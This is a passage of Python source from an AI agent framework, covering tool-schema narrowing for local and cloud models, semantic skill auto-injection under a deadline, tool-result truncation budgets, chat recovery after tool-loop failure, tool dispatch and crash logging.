        "voyager_auto_inject": True,
        "voyager_top_k": 3,
        "voyager_min_score": 0.3,
        "voyager_min_message_chars": 12,
    }

    def _load_skill_catalog_config(self) -> dict:
        """Load YAML from the _meta/skill-catalog skill (Move 3 strategy).

        Mtime-gated cache. Returns the legacy-preserving defaults
        (``mode=full``) when the skill or file is missing — a broken /
        empty YAML never crashes prompt assembly. Same shape as
        ``_load_chat_recovery_rules``.
        """
        import yaml

        if not self._skill_loader:
            return dict(self._SKILL_CATALOG_DEFAULTS)
        skills_dir = self._skill_loader._skills_dir
        config_path = skills_dir / "_meta" / "skill-catalog" / "config" / "catalog.yaml"
        if not config_path.is_file():
            self._skill_catalog_cache = dict(self._SKILL_CATALOG_DEFAULTS)
            self._skill_catalog_mtime = 0.0
            return dict(self._SKILL_CATALOG_DEFAULTS)
        try:
            mtime = config_path.stat().st_mtime
        except OSError:
            return getattr(self, "_skill_catalog_cache", None) or dict(self._SKILL_CATALOG_DEFAULTS)

        cached_mtime = getattr(self, "_skill_catalog_mtime", None)
        cached = getattr(self, "_skill_catalog_cache", None)
        if cached is not None and cached_mtime == mtime:
            return cached

        cfg: dict = dict(self._SKILL_CATALOG_DEFAULTS)
        try:
            with open(config_path, encoding="utf-8") as fh:
                loaded = yaml.safe_load(fh) or {}
            if isinstance(loaded, dict):
                # Shallow merge over defaults so partially-specified YAMLs
                # still pick up sensible fallbacks for missing fields.
                cfg.update(loaded)
                # Validate mode — unknown values fall back to "full".
                if cfg.get("mode") not in ("full", "catalog", "hybrid"):
                    cfg["mode"] = "full"
        except Exception:
            log.warning("Failed to load skill-catalog config", exc_info=True)

        self._skill_catalog_cache = cfg
        self._skill_catalog_mtime = mtime
        return cfg

    # -------- Move 3 follow-up — main-agent Voyager auto-injection --------

    def _budget_tools_for_local(
        self, model: str | None, tool_defs: list[dict] | None,
        *, module: str = "", text: str = "",
        relevant: list[str] | None = None, force_local: bool = False,
    ) -> list[dict] | None:
        """Trim the tool schema for a LOCALLY-SERVED model.

        Thin wrapper: the implementation moved to ``llm/local_tools.py`` on
        2026-09-12 so ``Agent.process_task`` and the orchestrator's subagent
        dispatch — which sent the full 141-tool schema to the same hardware —
        share ONE budget with ``chat``/``chat_stream`` instead of three.
        """
        from agntspace.llm.local_tools import budget_tools_for_local

        return budget_tools_for_local(
            model, tool_defs,
            router=self._model_router,
            skill_loader=getattr(self, "_skill_loader", None),
            module=module,
            text=text,
            resolver=self._namespace_resolver(),
            relevant=relevant,
            force_local=force_local,
        )

    async def _narrow_tools_for_cloud(
        self,
        model: str | None,
        user_message: str,
        tool_defs: list[dict] | None,
        *,
        history: list | None = None,
        module: str = "",
        skip: bool = False,
    ) -> list[dict] | None:
        """The tools a CLOUD turn is offered when ``[agent] narrow_cloud_tools``
        is on (``agent/cloud_tools.py``), and the start of the turn's
        ``request_tools`` record. Off, local, or ``skip`` (a bot thread or a
        preflight skill match already chose a small set): the list is returned
        without ``request_tools`` and no request can widen the turn.
        """
        from agntspace.agent import cloud_tools

        narrowed = bool(
            tool_defs and self._narrow_cloud_tools and not skip and not self._turn_is_local(model)
        )
        cloud_tools.begin_turn(narrowed=narrowed)
        if not narrowed:
            return cloud_tools.without_request_tool(tool_defs)
        cfg = cloud_tools.load_config(getattr(self, "_skill_loader", None))
        past = cloud_tools.int_setting(cfg, "history_user_turns", 3)
        texts = [user_message]
        if past and history:
            users = [
                m.content for m in history
                if getattr(m, "role", "") == "user" and isinstance(getattr(m, "content", None), str)
            ]
            texts.extend(users[-past:])
        extra: list[str] = []
        semantic = cloud_tools.int_setting(cfg, "semantic_candidates", 0)
        if semantic and user_message:
            try:
                extra = await self._semantic_tool_index().candidates(user_message, tool_defs, semantic)
            except Exception:
                log.debug("cloud tool narrowing: semantic candidates unavailable", exc_info=True)
        top_k = cfg.get("top_k")
        out = cloud_tools.narrow(
            tool_defs,
            resolver=self._namespace_resolver(),
            texts=texts,
            module=module,
            extra_names=extra,
            top_k=cloud_tools.int_setting(cfg, "top_k", 3) if top_k is not None else None,
        )
        log.debug(
            "cloud tool narrowing: %d of %d tools offered", len(out or []), len(tool_defs or []),
        )
        return out

    def _turn_is_local(self, model: str | None) -> bool:
        """Whether this turn's model is served locally.

        In local MODE the chat model is ``None`` (the configured local model is
        used implicitly), which the router's name test reads as "not local".
        """
        from agntspace.llm.local_tools import is_local

        if model is None and getattr(self, "_local_mode", False):
            return True
        return is_local(model, getattr(self, "_model_router", None))

    def _semantic_tool_index(self) -> Any:
        """The per-agent tool-vector index over the vault's embedding model."""
        index = getattr(self, "_semantic_tools", None)
        if index is None:
            from agntspace.llm.tool_relevance import SemanticToolIndex

            def _embedder() -> Any:
                embeddings = getattr(getattr(self, "_tool_executor", None), "_embeddings", None)
                getter = getattr(embeddings, "_get_model", None)
                return getter() if callable(getter) else None

            index = SemanticToolIndex(_embedder)
            self._semantic_tools = index
        return index

    async def _relevant_tools_for_turn(
        self, model: str | None, text: str, tool_defs: list[dict] | None,
    ) -> list[str]:
        """The tools this message is about, for a LOCAL turn: keyword matches
        first, then the semantic candidates (any language). ``[]`` for a cloud
        model, which is offered every tool anyway.

        When no namespace reaches the budget's two-keyword bar, one keyword is
        enough (``local_tools.tool_loop_tool_names``). This is the one place
        both chat paths ask, for local MODE and for a local model picked for a
        single conversation alike. On 2026-12-14 the fix lived only in
        ``chat_stream``'s local-mode branch: a conversation pinned to
        qwen2.5:14b on a server in cloud mode never reached it, got the static
        allowlist without ``list_line_items``, answered "I'll use the
        list_line_items tool", and stopped. With an empty relevant set the
        zero-tool reply review did not run either.
        """
        if not text or not tool_defs or not self._turn_is_local(model):
            return []
        from agntspace.llm.local_tools import relevant_tool_names, tool_loop_tool_names

        config = self._local_tool_config()
        resolver = self._namespace_resolver()
        keyword = relevant_tool_names(text, resolver, config, tool_defs)
        if not keyword:
            keyword = tool_loop_tool_names(text, resolver, config, tool_defs)
        semantic = await self._semantic_tool_index().candidates(
            text, tool_defs, config.get("semantic_candidates") if isinstance(config, dict) else None,
        )
        return list(dict.fromkeys(keyword + semantic))

    # Used when prompt.yaml has no ``no_tools_note``.
    _NO_TOOLS_NOTE_DEFAULT = (
        "IMPORTANT: You cannot call tools right now. Do NOT output JSON, "
        "tool_code, or any tool call syntax. Respond conversationally in plain "
        "natural language only. Nothing runs after this reply, so never say you "
        "will check, look up, search, fetch or do something: either answer from "
        "what you were given or say plainly that you could not look it up."
    )

    def _local_no_tools_note(self) -> str:
        """The system note for a local turn streamed without tools.

        Strategy text, so it lives in ``local-intents/config/prompt.yaml``
        (``no_tools_note``). It forbids promising an action, because this turn
        has none: on 2026-12-14 the old note said only "respond
        conversationally", and the model answered a ledger question with "I'll
        check your finance ledger" — a promise nothing would keep (Rule 16).
        """
        loader = getattr(self, "_skill_loader", None)
        if loader is not None and hasattr(loader, "load_skill_config_file"):
            try:
                block = loader.load_skill_config_file("local-intents", "prompt.yaml")
            except Exception:
                block = None
            note = block.get("no_tools_note") if isinstance(block, dict) else None
            if isinstance(note, str) and note.strip():
                return note.strip()
        return self._NO_TOOLS_NOTE_DEFAULT

    def _namespace_resolver(self) -> Any:
        """The tool-namespace resolver the registry was given at boot, or None."""
        return getattr(getattr(self, "_registry", None), "_namespace_resolver", None)

    def _local_tool_config(self) -> dict:
        """The local tool allowlist (see local_tools.yaml). Delegates."""
        from agntspace.llm.local_tools import load_local_tool_config

        return load_local_tool_config(getattr(self, "_skill_loader", None))

    def _narrow_tools_for_preflight_match(
        self,
        user_message: str,
        tool_defs: list[dict] | None,
    ) -> list[dict] | None:
        """Gap-5 (2026-05-27): when an EXECUTABLE skill matches the
        user's input, narrow the main agent's full tool surface
        (~85 tools) to that skill's ``tools_granted`` + a minimal
        read-only base. Prevents the local LLM from picking
        ``list_merge_proposals`` when the user asks "Who is X?" while
        the memory-recall skill is the obvious match.

        Mirrors the orchestrator's ``skill_scope`` pattern (already
        used for subagent dispatch since session 71) on the main
        chat path. YAML-toggleable via
        ``_meta/preflight-structural-gap/config/preflight.yaml``
        (default on; users opt out by setting
        ``narrow_main_agent_tools_to_matched_skill: false``).

        Fail-open at every boundary — broken preflight detection /
        broken skill_loader / broken activity logger NEVER prevents
        the agent from running. Returns the ORIGINAL ``tool_defs``
        (identity-preserved) when narrowing didn't fire so callers
        can't accidentally rely on a copy being returned.

        Emits one ``preflight_tool_narrowing`` decision row + one
        low-importance activity event when narrowing fires (caller
        doesn't need to instrument).
        """
        if not tool_defs or not self._skill_loader:
            return tool_defs
        try:
            from agntspace.agent.preflight import (
                _resolve_config,
                narrow_scope,
                narrow_tool_defs_for_skill,
                resolve_minimal_tool_base,
                resolve_top_executable_match,
                should_narrow_main_agent_tools,
            )
            cfg = _resolve_config(self._skill_loader)
            if not should_narrow_main_agent_tools(cfg):
                return tool_defs
            # B2 (2026-07-20): the narrowing exists for SMALL-model tool
            # confusion; in cloud mode it churns the tools array per turn
            # (match → ~5 tools, no match → ~85), and tools precede system
            # in the provider prompt-cache hash — every flip re-bills the
            # whole stable prefix. Default scope local_only; YAML `always`
            # restores the old behavior.
            if narrow_scope(cfg) == "local_only" and not self._local_mode:
                return tool_defs
            match = resolve_top_executable_match(
                user_message, self._skill_loader, self._registry, config=cfg,
            )
            if match is None:
                return tool_defs
            skill = self._skill_loader.get_skill(match.skill_name)
            if skill is None:
                return tool_defs
            minimal_base = resolve_minimal_tool_base(cfg)
            narrowed = narrow_tool_defs_for_skill(
                tool_defs, skill, minimal_base=minimal_base,
            )
            if narrowed is tool_defs:
                return tool_defs
            # Narrowing fired — observability.
            narrowed_names = [
                t.get("name") for t in narrowed if isinstance(t, dict)
            ]
            if self._decisions is not None:
                try:
                    asyncio.create_task(self._decisions.record(
                        actor="main",
                        action_type="preflight_tool_narrowing",
                        action_target=match.skill_name,
                        contract_action="",
                        contract_result="allowed",
                        rationale=(
                            "Narrowed main-agent tool set to "
                            f"{len(narrowed)} tools based on "
                            f"executable skill match (score "
                            f"{match.score:.2f}). Gap-5 fix prevents "
                            "wide-tool-surface mis-selection on small "
                            "local LLMs."
                        ),
                        details={
                            "skill": match.skill_name,
                            "match_score": match.score,
                            "match_kind": match.match_kind,
                            "tool_count_before": len(tool_defs),
                            "tool_count_after": len(narrowed),
                            "tool_names": narrowed_names[:20],
                        },
                    ))
                except Exception:
                    log.debug(
                        "preflight tool-narrowing decision-log emit failed",
                        exc_info=True,
                    )
            if self._activity is not None:
                try:
                    self._activity.log(
                        category="agent",
                        action="preflight_tool_narrowing",
                        summary=(
                            f"Narrowed tools to skill="
                            f"{match.skill_name} "
                            f"({len(tool_defs)}→{len(narrowed)})"
                        ),
                        details={
                            "skill": match.skill_name,
                            "tool_count_before": len(tool_defs),
                            "tool_count_after": len(narrowed),
                        },
                        importance="low",
                    )
                except Exception:
                    log.debug(
                        "preflight tool-narrowing activity log failed",
                        exc_info=True,
                    )
            return narrowed
        except Exception:
            log.debug("preflight tool-narrowing failed", exc_info=True)
            return tool_defs

    def _resolve_skill_activation(self, user_message: str) -> list[str]:
        """Pick skill names whose bodies get injected into THIS turn's prompt.

        Move 3 follow-up (2026-05-11): when catalog/hybrid mode is on, the
        stable prefix carries one-line catalog entries instead of full skill
        bodies. This helper runs semantic match against the user message
        and returns the top-K matched skill names. The caller renders their
        bodies into a system_suffix block (per-turn, not persisted, doesn't
        invalidate Sprint α's stable prefix).

        Fail-open at every boundary:
        - skill_loader missing → []
        - catalog mode is "full" → [] (bodies already in prompt, no need)
        - voyager_auto_inject is false → []
        - user message too short → []
        - SkillLoader has no embedder wired → [] (find_matching_skills returns [])
        - find_matching_skills raises → []

        Empty list means "don't inject anything this turn" — the agent
        falls back to using the catalog + explicit load_skill calls. Pure
        function over its inputs + the loader's state.
        """
        if not self._skill_loader:
            return []
        cfg = self._load_skill_catalog_config()
        # No-op when bodies are already in the prompt.
        if cfg.get("mode", "full") == "full":
            return []
        if not cfg.get("voyager_auto_inject", True):
            return []
        if not user_message or not isinstance(user_message, str):
            return []
        min_chars = int(cfg.get("voyager_min_message_chars", 12) or 0)
        if len(user_message.strip()) < min_chars:
            return []
        top_k = max(1, int(cfg.get("voyager_top_k", 3) or 1))
        min_score = float(cfg.get("voyager_min_score", 0.3) or 0.0)
        try:
            matches = self._skill_loader.find_matching_skills(
                task_text=user_message,
                top_k=top_k,
                scope=None,  # search across ALL active skills
                min_score=min_score,
            )
        except Exception:
            log.debug("voyager-auto-inject: find_matching_skills raised", exc_info=True)
            return []
        # 2026-05-12 night-7: telemetry. Emit ONE low-importance activity
        # event recording what the matcher picked (with scores) so users
        # and developers can verify Voyager is selecting reasonable skills.
        # Fires on EVERY non-short-circuit call — including the "no matches
        # above min_score" negative case so the legitimate-empty-result
        # signal is distinguishable from short-circuit paths (which emit
        # nothing). importance=low → lands in activity buffer but NOT the
        # toast feed.
        self._log_voyager_activation(matches, user_message, top_k, min_score)
        # find_matching_skills returns [(name, score), ...] sorted by score desc.
        return [name for name, _score in matches]

    def _log_voyager_activation(
        self,
        matches: list[tuple[str, float]],
        user_message: str,
        top_k: int,
        min_score: float,
    ) -> None:
        """Emit one low-importance telemetry event for the Voyager
        matcher's per-turn decision (Skill-catalog activation telemetry,
        2026-05-12 night-7).

        Called from ``_resolve_skill_activation`` AFTER ``find_matching_skills``
        returns, regardless of whether matches are empty. Short-circuit
        paths (mode=full / voyager disabled / loader missing / short
        message / find_matching_skills raised) emit NOTHING — those are
        expected non-firing cases and would spam the activity feed.

        Empty matches list IS a legitimate signal ("matcher fired but
        nothing passed min_score") — emitted with ``matched_count=0`` so
        users can distinguish "Voyager skipped" from "Voyager looked but
        found nothing." Total no-op when no activity logger is wired.
        """
        msg_chars = len(user_message)
        if matches:
            top_name, top_score = matches[0]
            summary = (
                f"Voyager matched {len(matches)} skill(s) — "
                f"top: {top_name} @ {top_score:.2f}"
            )
        else:
            summary = f"Voyager found no matches above min_score={min_score:.2f}"
        details = {
            "matched_count": len(matches),
            "top_k": top_k,
            "min_score": min_score,
            "message_chars": msg_chars,
            "matches": [
                {"name": name, "score": round(float(score), 3)}
                for name, score in matches
            ],
        }
        self._log_activity(
            "performance", "voyager_activation", summary, details, importance="low",
        )

    def _render_skill_activation_suffix(self, skill_names: list[str]) -> str:
        """Render matched-skill bodies as a per-turn system_suffix block.

        Returns empty string when the list is empty OR the loader is
        missing. The block is structured so the LLM understands it as
        "the following skills are relevant for THIS message; their
        instructions are below — you don't need to call load_skill for
        these."
        """
        if not skill_names or not self._skill_loader:
            return ""
        # B9 (2026-07-21): aggregate budget. Matches arrive highest-score-
        # first, so the budget keeps the BEST bodies and skips the tail —
        # VISIBLY (a note naming the omitted skills + how to load them;
        # Rule 20 — never a silent cap). Worst case before: top_k=3 large
        # skills = 53K chars (~13K tokens) into one turn's suffix.
        try:
            max_chars = int(
                self._load_skill_catalog_config().get("voyager_max_suffix_chars", 16000)
                or 0
            )
        except Exception:
            max_chars = 16000
        bodies: list[str] = []
        omitted: list[str] = []
        used_chars = 0
        for name in skill_names:
            skill = self._skill_loader.get_skill(name)
            if not skill or skill.status != "active":
                continue
            try:
                # Reuse the SkillLoader's full-render helper so format
                # matches what mode=full produces for the same skill.
                rendered = self._skill_loader._render_skill_full(skill)
            except Exception:
                # Best-effort: a single broken skill doesn't kill the
                # whole suffix.
                log.debug("voyager-auto-inject: render failed for %s", name, exc_info=True)
                continue
            if max_chars > 0 and used_chars + len(rendered) > max_chars:
                omitted.append(name)
                continue
            used_chars += len(rendered)
            bodies.append(rendered)
            activate_skill(name)
            # Bump usage sidecar (Hermes-inspired, 2026-05-16 night).
            # We're injecting the skill body into the prompt — that's
            # the canonical "real activation" signal. Distinct from
            # SkillLoader.get_skill's bump_load (which is rate-limited
            # because it also fires on every tool-dispatch lookup).
            # Fail-soft: broken recorder NEVER blocks suffix rendering.
            if self._skill_usage_recorder is not None:
                try:
                    self._skill_usage_recorder.bump_use(name, skill.path)
                except Exception:
                    log.debug("skill usage bump_use failed for %s", name, exc_info=True)
        omitted_note = ""
        if omitted:
            log.info(
                "voyager-auto-inject: %d skill body(ies) omitted for size "
                "(budget %d chars, used %d): %s",
                len(omitted), max_chars, used_chars, ", ".join(omitted),
            )
            omitted_note = (
                f"\n\n---\n\nNOTE: {len(omitted)} more matched skill(s) were "
                f"omitted to keep this block small: {', '.join(omitted)}. "
                "Call `load_skill` with a name to read an omitted body."
            )
        if not bodies:
            if omitted_note:
                # Everything matched was over-budget — still tell the model
                # WHAT matched and how to get it (never a silent cap).
                return (
                    "# Skills Matched For This Turn (bodies omitted for size)"
                    + omitted_note
                )
            return ""
        header = (
            "# Skills Activated For This Turn (auto-injected)\n\n"
            "The following skills matched the user's message semantically. "
            "Their full instructions are below — apply them when the request "
            "matches. You do NOT need to call `load_skill` for these; the "
            "bodies are already in context."
        )
        return header + "\n\n---\n\n" + "\n\n---\n\n".join(bodies) + omitted_note

    # -------- P4.7 Fix #3 (2026-05-17) — Voyager skill match deadline --------

    # 200ms ceiling on the per-turn skill-activation match. Embedding cache
    # hits are sub-millisecond; cold Ollama round-trips are 50-100ms; the
    # cap protects the chat hot path when Ollama is queued behind heavy
    # background work. On timeout the chat falls through to no auto-inject;
    # the agent can still call `load_skill` explicitly if it needs a body.
    _VOYAGER_DEADLINE_SECONDS: float = 0.2  # arch:deterministic — TTFT ceiling

    async def _resolve_skill_activation_with_deadline(self, user_message: str) -> list[str]:
        """Run `_resolve_skill_activation` in a worker thread with a deadline.

        The sync helper calls `find_matching_skills` which embeds the query
        text — if Ollama is slow, that blocks the event loop. Running it in
        a thread + `asyncio.wait_for` keeps the chat path responsive at the
        cost of an orphan worker thread that finishes its embed call into
        the void. Fail-open: timeout, cancellation, or any exception
        returns an empty list (caller renders no suffix).
        """
        try:
            return await asyncio.wait_for(
                asyncio.to_thread(self._resolve_skill_activation, user_message),
                timeout=self._VOYAGER_DEADLINE_SECONDS,
            )
        except TimeoutError:
            log.debug(
                "voyager skill match exceeded %.0fms deadline; falling back to empty",
                self._VOYAGER_DEADLINE_SECONDS * 1000,
            )
            return []
        except asyncio.CancelledError:
            raise
        except Exception:
            log.debug("voyager skill match raised", exc_info=True)
            return []

    # -------- Tool-result truncation (single entry point for all 8 chat-path sites) --------

    def _load_tool_result_limits_config(self):
        """Load YAML from the _meta/tool-result-limits skill (Rule 12 strategy).

        Mtime-gated cache. Returns the deterministic default config when
        the skill or file is missing — the engine ships safe defaults
        (8 KB inline budget, 600-char preview, 50 MB store) so a fresh
        install never breaks.
        """
        from agntspace.infra.tool_result_limits import ToolResultLimitsConfig

        if not self._skill_loader:
            return getattr(self, "_tool_limits_cache", None) or ToolResultLimitsConfig()
        skills_dir = getattr(self._skill_loader, "_skills_dir", None)
        if skills_dir is None:
            return ToolResultLimitsConfig()
        config_path = skills_dir / "_meta" / "tool-result-limits" / "config" / "limits.yaml"
        if not config_path.is_file():
            self._tool_limits_cache = ToolResultLimitsConfig()
            self._tool_limits_mtime = 0.0
            return self._tool_limits_cache
        try:
            mtime = config_path.stat().st_mtime
        except OSError:
            return getattr(self, "_tool_limits_cache", None) or ToolResultLimitsConfig()

        cached_mtime = getattr(self, "_tool_limits_mtime", None)
        cached = getattr(self, "_tool_limits_cache", None)
        if cached is not None and cached_mtime == mtime:
            return cached

        cfg = ToolResultLimitsConfig()
        try:
            import yaml as _yaml
            with open(config_path, encoding="utf-8") as fh:
                loaded = _yaml.safe_load(fh) or {}
            if isinstance(loaded, dict):
                # YAML schema: top-level `enabled`, nested `truncation:` block.
                trunc = loaded.get("truncation") if isinstance(loaded.get("truncation"), dict) else {}
                cfg = ToolResultLimitsConfig.from_yaml_block({
                    "enabled": loaded.get("enabled", True),
                    "max_bytes_inline": trunc.get("max_bytes_inline"),
                    "preview_chars": trunc.get("preview_chars"),
                    "max_bytes_per_turn": trunc.get("max_bytes_per_turn"),
                })
        except Exception:
            log.warning("Failed to load tool-result-limits config", exc_info=True)

        self._tool_limits_cache = cfg
        self._tool_limits_mtime = mtime
        return cfg

    @staticmethod
    def _new_turn_tool_budget(config=None) -> dict:
        """Fresh per-turn tool-result budget counter.

        Returns ``{"used": 0, "max": <bytes>}`` — a mutable dict threaded
        through one chat turn's tool loop so :meth:`_format_tool_result_for_context`
        can enforce an aggregate ceiling across ALL results (not just per-
        result). ``max <= 0`` disables the ceiling. Created once before the
        round loop and passed to every result-injection call in that turn.
        """
        mx = 0
        if config is not None:
            try:
                mx = int(getattr(config, "max_bytes_per_turn", 0) or 0)
            except Exception:  # noqa: BLE001
                mx = 0
        return {"used": 0, "max": max(0, mx)}

    def _format_tool_result_for_context(
        self, result: object, tool_name: str = "", *, turn_budget: dict | None = None,
    ) -> str:
        """Single truncate-and-stash entry point for tool-result LLM injection.

        Replaces ad-hoc ``json.dumps(result)`` and ``result_json[:2000]``
        patterns across all 8 chat-path call sites in this file.
        Pass-through on small payloads (under the inline budget); stashes
        oversized payloads in :class:`ToolResultStore` and returns a
        structured placeholder with a retrieval handle.

        ``turn_budget`` (optional, accumulator call sites only): a mutable
        ``{"used": int, "max": int}`` dict spanning one chat turn. Once the
        running turn total crosses ``max`` bytes, this result is force-stashed
        (placeholder + handle) even if individually under the per-result cap —
        the aggregate insurance against a single turn piling many tools into
        one context. One-shot summary sites pass ``None`` and are unaffected.

        Failsafe: any error in the truncator or store falls back to bare
        ``json.dumps`` (or ``repr`` for unserializable types) so the chat
        path NEVER raises because of result formatting.
        """
        force_stash = False
        if turn_budget is not None:
            try:
                mx = int(turn_budget.get("max", 0) or 0)
                if mx > 0 and int(turn_budget.get("used", 0) or 0) >= mx:
                    force_stash = True
            except Exception:  # noqa: BLE001
                force_stash = False
        try:
            from agntspace.infra.tool_result_limits import (
                prepare_tool_result_for_llm,
            )
            formatted = prepare_tool_result_for_llm(
                result,
                tool_name=tool_name or "",
                config=self._load_tool_result_limits_config(),
                force_stash=force_stash,
            )
        except Exception as exc:  # noqa: BLE001
            log.warning(
                "tool-result truncator failed for tool=%s: %s",
                tool_name, exc,
            )
            try:
                import json as _json
                formatted = _json.dumps(result, default=str)
            except Exception:  # noqa: BLE001
                formatted = repr(result)[:2000]
        # Bump the running turn total (fail-soft — budget accounting must
        # never break the chat path).
        if turn_budget is not None:
            try:
                turn_budget["used"] = int(turn_budget.get("used", 0) or 0) + len(
                    formatted.encode("utf-8", "replace"),
                )
            except Exception:  # noqa: BLE001
                pass
        return formatted

    async def _run_chat_recovery(
        self,
        messages: list,
        system: str,
        trigger: str,
        tools_attempted: list[str],
        success_count: int,
        error_count: int,
        model: str | None = None,
    ):
        """Fix 1 + Fix 5 recovery handler.

        Called when either the error-fatigue circuit breaker fires OR the
        tool loop exhausts ``max_rounds`` without settling. Summarises
        what actually happened using the FULL messages context (every
        tool call + result across rounds) — never re-streams from raw
        history, which would produce a generic preamble.

        Yields ``StreamChunk`` deltas for the user. Returns the final
        persisted text so the caller can decide whether to save.

        On LLM failure, writes the deterministic fallback template so
        the user ALWAYS gets an honest, grounded message.
        """
        from agntspace.llm.base import Message as LLMMessage

        rules = self._load_chat_recovery_rules() or {}
        exh = {**self._RECOVERY_DEFAULTS["exhaustion"], **(rules.get("exhaustion") or {})}
        fb = {**self._RECOVERY_DEFAULTS["fallback"], **(rules.get("fallback") or {})}

        # Emit a high-importance activity event BEFORE the recovery call so
        # /activity shows the trigger regardless of whether the recovery
        # succeeds or falls back.
        try:
            self._log_activity(
                "llm",
                f"chat_{trigger}",
                (
                    f"Chat recovery triggered ({trigger}): "
                    f"{len(tools_attempted)} tools attempted, "
                    f"{success_count} succeeded, {error_count} failed"
                ),
                {
                    "trigger": trigger,
                    "tools_attempted": tools_attempted,
                    "success_count": success_count,
                    "error_count": error_count,
                },
                importance="high",
            )
        except Exception:
            pass

        directive = exh.get("directive", "")
        recovery_msgs = list(messages) + [
            LLMMessage(role="user", content=directive),
        ]

        text = ""
        try:
            # The TURN's model, never the provider default (2026-09-18): a
            # conversation pinned to one model had its failure summary written
            # by another, and the chip said so — the owner read it as the
            # picker being ignored.
            _rkw = {"model": model} if model else {}
            async for chunk in self._llm.stream(messages=recovery_msgs, system=system, **_rkw):
                text += chunk.delta
                yield chunk
                if chunk.done and not text.strip():
                    text = ""  # LLM returned empty — fall to template
        except Exception as exc:
            log.warning("Chat recovery LLM call failed: %s — using template", exc)
            text = ""

        if not text.strip():
            template = fb.get("template", self._RECOVERY_DEFAULTS["fallback"]["template"])
            text = template.format(
                tools_attempted=len(tools_attempted),
                success_count=success_count,
                error_count=error_count,
            )
            # Stream the fallback in one chunk so the UI sees it.
            yield StreamChunk(delta=text)

        yield StreamChunk(delta="", done=True)
        # Return the final text via the generator's `value` on StopAsyncIteration.
        # Async generators can't return values, so callers read `text` via the
        # last yielded StreamChunk and persist themselves. Here we only yield;
        # the caller's `async for` loop accumulates the text from deltas.

    def _load_tool_outcome_rules(self) -> dict:
        """Load YAML rules from the _meta/tool-outcome-classify skill.

        Mtime-gated cache. Returns an empty dict when the skill or config
        file is missing — the classifier then falls back to its deterministic
        structural rules (dict-with-error → failed, etc.) without any
        per-tool zero-effect detection.
        """
        import yaml

        if not self._skill_loader:
            return getattr(self, "_outcome_rules_cache", {}) or {}
        skills_dir = self._skill_loader._skills_dir
        config_path = skills_dir / "_meta" / "tool-outcome-classify" / "config" / "outcomes.yaml"
        if not config_path.is_file():
            self._outcome_rules_cache = {}
            self._outcome_rules_mtime = 0.0
            return {}
        try:
            mtime = config_path.stat().st_mtime
        except OSError:
            return getattr(self, "_outcome_rules_cache", {}) or {}

        cached_mtime = getattr(self, "_outcome_rules_mtime", None)
        cached = getattr(self, "_outcome_rules_cache", None)
        if cached is not None and cached_mtime == mtime:
            return cached

        rules: dict = {}
        try:
            with open(config_path, encoding="utf-8") as fh:
                loaded = yaml.safe_load(fh) or {}
            if isinstance(loaded, dict):
                rules = loaded
        except Exception:
            log.warning("Failed to load tool-outcome-classify rules", exc_info=True)

        self._outcome_rules_cache = rules
        self._outcome_rules_mtime = mtime
        return rules

    async def _dispatch_tool(self, tool_name: str, tool_input: dict) -> dict:
        """Unified tool dispatcher. Resolves a tool by name and executes it.

        Fix 6: resolution order is the same for local AND cloud mode:
          1. MCP external tool (prefix ``mcp_``) → await MCP client call.
          2. Registry tool with ``async_handler`` → await directly (no thread
             pool — same event loop, contextvars inherited naturally).
          3. Registry tool with sync ``handler`` → run_in_executor with
             ``contextvars.copy_context()`` so correlation_id / goal_id /
             authorized_actions survive the thread boundary (Fix 3).
          4. Fallback to ``ToolExecutor.execute()`` (sync, thread pool, also
             copy_context-wrapped) — covers tools registered exclusively as
             ``_exec_<name>`` methods on the executor itself.

        Exceptions inside handlers are caught and converted to
        ``{"error": <message>}`` with the traceback escalated via
        ``_log_tool_crash`` (Fix 8). The caller (``_execute_tool``) classifies
        the returned dict and records the outcome in the decision log (Fix 2).

        The resolution itself lives in ``agent/tool_dispatch.run_tool``, which
        the local path and the orchestrator's subagent loop call too.
        """
        from agntspace.agent.tool_dispatch import run_tool

        return await run_tool(
            tool_name, tool_input,
            registry=self._registry,
            tool_executor=self._tool_executor,
            on_crash=self._log_tool_crash,
        )

    def _record_skill_use(self, skill_name: str) -> None:
        """Count one use of a skill in its usage sidecar. Fail-soft: a broken
        recorder or an unknown skill never fails the run that used it."""
        from agntspace.activity.decisions import uncounted_mutations

        recorder = getattr(self, "_skill_usage_recorder", None)
        loader = getattr(self, "_skill_loader", None)
        if recorder is None or loader is None:
            return
        try:
            skill = loader.get_skill(skill_name)
            if skill is not None:
                with uncounted_mutations():
                    recorder.bump_use(skill_name, skill.path)
        except Exception:  # noqa: BLE001 — usage is bookkeeping; the run stands
            log.debug("skill usage bump_use failed for %s", skill_name, exc_info=True)

    def _log_tool_crash(
        self, tool_name: str, tool_input: dict, exc: BaseException, branch: str,
    ) -> None:
        """Fix 8: route unhandled tool exceptions to ErrorLogger +
        high-importance activity event so /logs and /activity surface them.

        Without this, exceptions become ``{"error": str(e)}`` and the LLM
        reads them as normal tool output. Maintainers have no visibility
        unless they read server stderr.

        Sync signature (called from sync handlers inside ``_dispatch_tool``'s
        except branches); the persistent error_logs write is async so we
        schedule it via ``asyncio.create_task`` when a loop is running and
        fall back to stderr logging otherwise.
        """
        import asyncio as _asyncio
        import traceback as _tb

        from agntspace.infra.error_log_forwarder import RECORDED_ATTR

        # persisted below via log_exception — not forwarded a second time
        log.exception(
            "Tool crash in %s (%s): %s", tool_name, branch, exc,
            extra={RECORDED_ATTR: True},
        )

        # 1. Persistent error_logs row (SQLite, async) — fire-and-forget
        #    so the tool loop isn't blocked on DB write. The ErrorLogger
        #    itself swallows any failure so this task never raises.
        err_logger = getattr(self, "_error_logger", None)
        if err_logger is not None and hasattr(err_logger, "log_exception"):
            try:
                loop = _asyncio.get_running_loop()
                loop.create_task(err_logger.log_exception(
                    exc,
                    source=f"tool:{tool_name}",
                    context={
                        "tool": tool_name,
                        "branch": branch,
                        "input_keys": sorted(tool_input.keys()) if isinstance(tool_input, dict) else [],
                    },
                    status_code=500,
                ))
            except RuntimeError:
                # No running loop — happens in test harnesses running the
                # agent directly without an event loop. Preserve the
                # traceback in the Python logger so it's not completely lost.
                tb_text = "".join(_tb.format_exception(type(exc), exc, exc.__traceback__))[:4000]
                log.error("Tool crash (no loop): %s\n%s", tool_name, tb_text)
            except Exception:
                log.debug("ErrorLogger scheduling failed", exc_info=True)

        # 2. High-importance activity event so the user sees it in /activity.
        self._log_activity(
            "tool", "crashed",
            f"Tool {tool_name} crashed: {type(exc).__name__}: {str(exc)[:160]}",
            {
                "tool": tool_name,
                "branch": branch,
                "error_type": type(exc).__name__,
                "input_keys": sorted(tool_input.keys()) if isinstance(tool_input, dict) else [],
            },
            importance="high",
